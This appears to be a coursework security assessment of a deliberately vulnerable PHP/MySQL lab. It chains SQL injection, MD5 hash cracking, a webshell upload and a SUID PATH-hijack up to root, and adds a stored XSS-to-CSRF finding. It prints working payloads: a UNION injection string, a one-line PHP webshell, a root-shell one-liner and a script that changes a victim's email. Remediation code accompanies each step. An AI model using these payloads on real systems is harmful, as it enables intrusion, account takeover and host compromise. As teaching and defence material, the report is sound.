# Security Assessment Report — Chapter & Verse (Vulnerable Lab)

**Scope:** a purpose-built, intentionally vulnerable PHP/MySQL application
(`docker-compose` lab) demonstrating **one continuous attack chain** that takes an
unauthenticated outsider all the way to **root** on the host.
**Environment:** `php:8.2-apache` + `mysql:8.0`, app at `http://localhost:8088`.
**Audience:** university cybersecurity coursework.

> Every proof-of-concept below was executed against the running lab; quoted outputs
> are real. The application is insecure **by design** — do not deploy it anywhere
> reachable by others.

## Summary — the chain

| Step | Vulnerability | CWE | Result |
|------|---------------|-----|--------|
| 1 | SQL injection (UNION) in catalogue search | CWE-89 | Leak admin’s MD5 password hash |
| 2 | Weak password storage (unsalted MD5) + weak password | CWE-916 / CWE-521 | Crack the hash → `trustno1` |
| 3 | Unrestricted file upload behind admin login | CWE-434 | Admin login → webshell → RCE as `www-data` |
| 4 | SUID binary with unsanitised `PATH` | CWE-426 / CWE-250 | Local privilege escalation → **root** |

Each step **depends on the previous one**: no hash without the SQLi, no admin login
without the crack, no upload without the admin session, no root without the shell.

A separate, non-chain issue (stored XSS → CSRF) is recorded at the end as an
**Additional Finding**.

---

# The Attack Chain

## Vulnerability (chain overview)
A single application combines four independent weaknesses that compose into a full
compromise: user input is concatenated into SQL; passwords are stored as unsalted
MD5; an upload feature performs no content validation; and a SUID-root helper trusts
`$PATH`. Individually each is serious; chained, they turn an anonymous HTTP client
into `root`.

## Impact (chain overview)
Complete compromise of both the **application** (full admin account takeover and data
disclosure) and the **host** (arbitrary command execution as root). An attacker could
read or alter all data, backdoor the site, pivot to other services on the machine, or
destroy it.

---

## Step 1 — SQL Injection → leak the admin hash

**Vulnerability.** `app/vuln-sqli/search.php` builds its query by string
concatenation:
```php
$query = "SELECT id, title, price FROM books WHERE title LIKE '%$q%'";
```
Attacker-controlled `$q` becomes part of the SQL, enabling UNION-based extraction.

**Proof of concept.**
```text
search box / q =
  zzz' UNION SELECT id,CONCAT(username,0x3a,password),role FROM users WHERE username='admin'-- -

=> admin:5fcfd41e547a12215b173ff47fdd3739
```

**Remediation — parameterised queries (keep data out of the command):**
```php
$term = '%' . addcslashes($_GET['q'] ?? '', '%_\\') . '%';
$stmt = $mysqli->prepare('SELECT id, title, price FROM books WHERE title LIKE ?');
$stmt->bind_param('s', $term);
$stmt->execute();
$res = $stmt->get_result();
```
Also apply least privilege to the DB account (no `FILE`, only CRUD on `appdb`) and
disable verbose error output in production.

---

## Step 2 — Offline cracking of the weak hash

**Vulnerability.** Passwords are stored as **unsalted MD5** (`CWE-916`), and the admin
chose a password present in `rockyou.txt` (`CWE-521`). Unsalted MD5 is billions of
guesses/second, and dictionary words fall immediately.

**Proof of concept.**
```bash
echo 5fcfd41e547a12215b173ff47fdd3739 > hash.txt
hashcat -m 0 -a 0 hash.txt rockyou.txt      # mode 0 = raw MD5
hashcat -m 0 --show hash.txt
```
```text
Status......: Cracked
5fcfd41e547a12215b173ff47fdd3739:trustno1      # rockyou line #1001
```
(John the Ripper equivalent: `john --format=raw-md5 --wordlist=rockyou.txt hash.txt`.)

**Remediation — strong, salted, slow hashing + a password policy:**
```php
// store
$hash = password_hash($plaintext, PASSWORD_DEFAULT);   // bcrypt/argon2, per-user salt
// verify
if (password_verify($plaintext, $row['password'])) { /* ok */ }
```
Enforce length/complexity and screen new passwords against known-breached lists so a
leaked hash is not trivially reversible.

---

## Step 3 — Admin login → unrestricted upload → RCE

**Vulnerability.** The upload is correctly **gated to admins**:
```php
// app/vuln-upload/upload.php (access gate — runs before any output)
if (empty($_SESSION['user_id']) || ($_SESSION['role'] ?? '') !== 'admin') {
    header('Location: /login.php'); exit;
}
```
…but once an admin session exists, the upload itself does **no validation**:
```php
$name = basename($_FILES['file']['name']);   // trusts the client filename
move_uploaded_file($_FILES['file']['tmp_name'], $UP_DIR . '/' . $name);  // no checks
```
The folder is web-accessible and executes PHP. The gate restricts *who* can upload; it
does nothing about *what* can be uploaded — and the cracked admin password satisfies
the gate.

**Proof of concept.**
```text
# the gate works: non-admins are blocked
anon  -> 302 /login.php
alice -> 302 /login.php                 (logged-in regular user)

# cracked creds satisfy the gate
login admin/trustno1 -> 302 /index.php
GET /vuln-upload/upload.php (as admin) -> 200  ("Store media" form)

# upload a webshell, then run commands
shell.php = <?php system($_GET["cmd"]); ?>
GET /vuln-upload/uploads/shell.php?cmd=id
  => uid=33(www-data) gid=33(www-data) groups=33(www-data),999(sqlshare)
```

**Remediation — validate by content, not by name; make uploads non-executable:**
```php
$allowed = ['image/jpeg'=>'jpg','image/png'=>'png'];
$mime = (new finfo(FILEINFO_MIME_TYPE))->file($_FILES['file']['tmp_name']);
if (!isset($allowed[$mime])) { http_response_code(415); exit('File type not allowed.'); }
// re-encode images to strip embedded payloads; never reuse the client name/extension
$dest = $UP_DIR . '/' . bin2hex(random_bytes(16)) . '.' . $allowed[$mime];
imagejpeg(imagecreatefromstring(file_get_contents($_FILES['file']['tmp_name'])), $dest);
```
Store uploads outside the web root (or disable execution there, e.g. an `uploads/`
`.htaccess` with `php_admin_flag engine off` + `SetHandler none`). Keep the admin gate —
it is good defence-in-depth, just not a substitute for upload validation.

---

## Step 4 — Local privilege escalation to root

**Vulnerability.** `/usr/local/bin/backup-helper` is SUID-root and calls `tar` by a
relative name, trusting the inherited `$PATH` (`CWE-426` untrusted search path).

**Proof of concept** (run through the webshell from Step 3):
```bash
cd /tmp && printf '#!/bin/sh\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n' > tar \
  && chmod +x tar && PATH=/tmp:$PATH /usr/local/bin/backup-helper && /tmp/rootbash -p -c 'id; cat /root/flag.txt'
```
```text
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data),999(sqlshare)
FLAG{root_access_achieved_in_lab}
```

**Remediation — remove the SUID path-trust, and contain the blast radius:**
```c
/* call external tools by absolute path with a scrubbed environment; drop privilege */
char *env[] = { "PATH=/usr/bin:/bin", NULL };
execle("/bin/tar", "tar", "-czf", "/var/backups/webroot.tar.gz",
       "-C", "/var/www", "html", (char*)NULL, env);
```
```bash
chmod u-s /usr/local/bin/backup-helper      # drop SUID if the helper isn't essential
```
```yaml
# docker-compose.yml — stop a web-level RCE from becoming root
web:
  security_opt: ["no-new-privileges:true"]
  cap_drop: ["ALL"]
  read_only: true
  tmpfs: ["/tmp"]
```

---

## Consolidated remediation checklist (chain)

- [ ] Parameterised queries everywhere; least-privilege DB account; no verbose errors.
- [ ] `password_hash()` / `password_verify()` (bcrypt/argon2); password policy + breach screening.
- [ ] Uploads: content-type allow-list, re-encode, random name, **non-executable** directory (ideally outside the web root). Keep the admin gate as defence-in-depth.
- [ ] No SUID binaries that call programs via `$PATH`; absolute paths + clean environment; drop the SUID bit where possible.
- [ ] Container hardening: `no-new-privileges`, `cap_drop: ALL`, read-only FS, unprivileged runtime user — so a single web bug cannot reach root.

---

# Additional Finding (not part of the chain): Stored XSS → CSRF

**Vulnerability.** `app/vuln-xss-csrf/comment.php` echoes review text with no output
encoding and no CSP (`echo $row['body'];`), and `app/vuln-xss-csrf/change_email.php`
changes the account email on POST with **no anti-CSRF token**. A stored review can run
script in any viewer’s session — including an admin’s — and silently change their email.

**Impact.** Account takeover of any user who views a malicious review (changing the
email is the first move; password-reset links then flow to the attacker). This is a
powerful bug, but it is a **separate path** from the root chain above.

**Proof of concept.**
```text
store review: <script>fetch('/vuln-xss-csrf/change_email.php',{method:'POST',
  headers:{'Content-Type':'application/x-www-form-urlencoded'},
  credentials:'include',body:'email=attacker@evil.test'})</script>
=> served back verbatim; when the victim views the page their email changes to the attacker's.
```

**Remediation.**
```php
echo htmlspecialchars($row['body'], ENT_QUOTES | ENT_HTML5, 'UTF-8');   // encode output
header("Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'");
// require a per-session CSRF token on every state change:
if (!hash_equals($_SESSION['csrf'] ?? '', $_POST['csrf'] ?? '')) { http_response_code(403); exit; }
// and harden the session cookie: HttpOnly + SameSite=Strict + Secure
```
Both fixes are needed together: output encoding + CSP remove the XSS, and the CSRF
token stops forged cross-origin state changes.
